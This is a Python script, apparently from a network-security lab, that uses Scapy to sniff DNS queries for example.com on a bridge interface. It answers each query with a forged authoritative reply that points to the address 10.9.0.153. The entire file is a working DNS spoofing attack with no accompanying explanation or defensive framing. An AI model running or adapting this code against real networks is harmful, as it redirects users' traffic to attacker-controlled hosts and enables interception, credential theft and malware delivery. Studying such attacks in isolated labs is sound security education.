#!/usr/bin/env python3
from scapy.all import *

# Define the domain to spoof
NS_NAME = "example.com"
FAKE_IP = "10.9.0.153"  # IP address to redirect

# Function to spoof DNS response
def spoof_dns(pkt):
    if DNS in pkt and NS_NAME in pkt[DNS].qd.qname.decode('utf-8'):
        print(pkt.sprintf("{DNS: %IP.src% --> %IP.dst%: %DNS.id%}"))

        # Create spoofed DNS response
        ip = IP(src=pkt[IP].dst, dst=pkt[IP].src)  # Swap src and dst IPs
        udp = UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport)  # Swap UDP ports
        anssec = DNSRR(rrname=pkt[DNS].qd.qname, ttl=60, rdata=FAKE_IP)  # Fake DNS answer
        dns = DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd, an=anssec)  # Build DNS reply
        spoofpkt = ip / udp / dns  # Assemble spoofed DNS packet

        # Send the spoofed packet
        send(spoofpkt, verbose=0)
        print("Spoofed DNS response sent: {}".format(FAKE_IP))

# Sniff DNS packets
myFilter = "udp port 53"  # Filter for DNS packets
pkt = sniff(iface="br-b7f314cda2c9", filter=myFilter, prn=spoof_dns)